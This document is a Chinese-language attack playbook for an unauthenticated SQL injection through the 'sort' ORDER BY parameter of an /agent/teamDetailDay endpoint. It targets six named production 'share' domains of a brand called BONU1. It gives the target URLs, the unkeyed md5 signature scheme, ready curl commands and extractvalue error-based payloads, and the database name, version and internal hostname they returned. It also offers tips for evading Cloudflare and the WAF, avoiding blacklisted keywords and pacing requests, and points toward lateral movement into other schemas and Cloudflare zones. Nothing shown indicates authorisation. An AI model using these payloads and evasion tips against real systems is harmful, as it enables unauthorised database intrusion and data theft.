# BONU1 六台分享域 cc-account-api /agent/teamDetailDay sort 未授权 ORDER BY 注入

## 0. 结论

6 个 BONU1 品牌分享域是**同一份 cc-account-api 代码**的网关，根级 `POST /agent/teamDetailDay`
零凭据放行；`sort` 被原样拼进 `ORDER BY`，用 `extractvalue` 报错通道可只读读出数据库身份：

| 项 | 值 |
|---|---|
| database() | `p7_cc-pay-center` |
| version() | `8.0.44` |
| @@hostname | `ip-172-30-1-143` |

即 6 个新的**未授权生产数据面入口**，落在已存在的 p7 生产库上，不是新库。

## 1. 入口清单（6 台，判据完全一致）

```
https://share.bonu1pro.com/agent/teamDetailDay
https://share.bonu1hub.com/agent/teamDetailDay
https://share.bonu1club.com/agent/teamDetailDay
https://share.bonu1web.com/agent/teamDetailDay
https://share.bonu1online.com/agent/teamDetailDay
https://share-aa56qdsef7.bonu1game.com/agent/teamDetailDay
```

域清单来源：p7 库 `p7_cc-admin-api`.common_agent_url_robin 的 6 行（运营方自己把域登记为业务分享入口）。
5 个 `.com` zone 的 NS 为 `nova.ns.cloudflare.com` / `rudy.ns.cloudflare.com`（同一 CF 账户，
可用于横向找同账户下的其他 zone）。

## 2. 前置条件

- 目标 443 可达。本批 **Cloudflare 前置，但本机直连即可回源**：
  `curl.exe --noproxy "*" --ssl-no-revoke`（socks 10808/21102 在本轮已失效，不需要代理）。
- 无需账号、会话、Cookie、Token。
- 串行 ≥3.4s，只读 SELECT/extractvalue，不堆叠、不写、不 DML/DDL。
- URL 里显式写 `%27` / `%20` / `%2C`；用 python requests 时默认把空格编码成 `+`，
  会被 CF/WAF 挡成 403 假阴性。

## 3. 签名口径（无密钥 md5）

- query：`?sign=md5("")` = `d41d8cd98f00b204e9800998ecf8427e`（中间件不校验）
- body：`sign=md5("{ms},{uid},{search}")`，例 `ms=AUTO,uid=64099670,search=0`
  → `97b124c04a83cfde5404e85c185bafdc`
- **`sort` 不在签名覆盖范围**，改 sort 不需要重签；`uid` 不需要真实存在
  （注入发生在 ORDER BY 解析期，`list` 为空不影响判定）。

## 4. 第 0 步：判部署形态（决定有没有 /api 前缀）

```bash
curl.exe -sk --noproxy "*" --ssl-no-revoke https://share.bonu1pro.com/
# 200 / 88B / Server: cloudflare
# {"code":90,"msg":"System exception occurred, please contact customer service","data":{}}

curl.exe -sk --noproxy "*" --ssl-no-revoke https://share.bonu1pro.com/api/system/getInfo
# 200 / 31B
# {"code":100,"msg":"","data":{}}
```

⇒ cc-account-api 同代码、**根级路由**，接口是 `/agent/teamDetailDay`（不是 `/api/agent/...`）。
（对照：CF 前置 + nginx 只反代 `/api` 前缀的实例，`GET /` 会是 404/548B nginx。）

## 5. 第 1 步：基线（先确认签名口径与可达）

```bash
curl.exe -sk --noproxy "*" --ssl-no-revoke -X POST \
  "https://share.bonu1pro.com/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data "uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc"
```

期望：

```
HTTP 200 / 54B
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

（若回签名错误，是 body sign 口径错：只覆盖 `ms,uid,search` 三段。）

## 6. 第 2 步：判注入 + 只读读数（sign 完全不动，只改 sort）

```bash
# 库名
... --data "uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc%2Cextractvalue(1%2Cconcat(0x7e%2C(SELECT%20database())))&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc"

# 版本
... sort=desc%2Cextractvalue(1%2Cconcat(0x7e%2C(SELECT%20version())))

# 主机名（@@ 常被黑名单，走 performance_schema 更稳）
... sort=desc%2Cextractvalue(1%2Cconcat(0x7e%2C(SELECT%20variable_value%20FROM%20performance_schema.global_variables%20WHERE%20variable_name=0x686f73746e616d65%20LIMIT%201)))
```

回显（HTTP 仍是 200，报错正文内嵌 500）：

```
XPATH syntax error: '~p7_cc-pay-center'
XPATH syntax error: '~8.0.44'
XPATH syntax error: '~ip-172-30-1-143'
```

**判据**：基线 `200 / code=0 / list 空` vs 注入后报错正文出现 `'~<值>'` 即注入成立；
6 台 `database()` 同为 `p7_cc-pay-center` ⇒ 同一 p7 生产库，非新库。

**证伪条件**：任一主机 `sort=desc'` 或 `extractvalue` 返回正常 list、
或 `database()` 不是 `p7_cc-pay-center`，则本条结论对该主机不成立。

## 7. 失败常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 403 / 17B `error code: 1006` | 出口被 Cloudflare 拦；换出口或改 `--noproxy "*"` 直连 |
| 200 但 code 为签名错误 | body sign 口径错（应为 `md5("{ms},{uid},{search}")`） |
| 403 假阴性、参数被改写 | 空格被编成 `+`；URL 内显式 `%20` `%27` `%2C` |
| 503 / 超时 | 频率过快；串行 ≥3.4s |
| `@@hostname` / `user()` 报语法或空 | 触发黑名单；改用 `performance_schema.global_variables`（variable_name 用 hex） |

## 8. 边界

仅只读 `extractvalue` / SELECT；无写、无 DDL/DML/INTO OUTFILE、不堆叠语句、不爆破、
未投任何登录凭据。横向读库（`p7_cc-admin-api` 等 schema）按需另开，注意控制频率。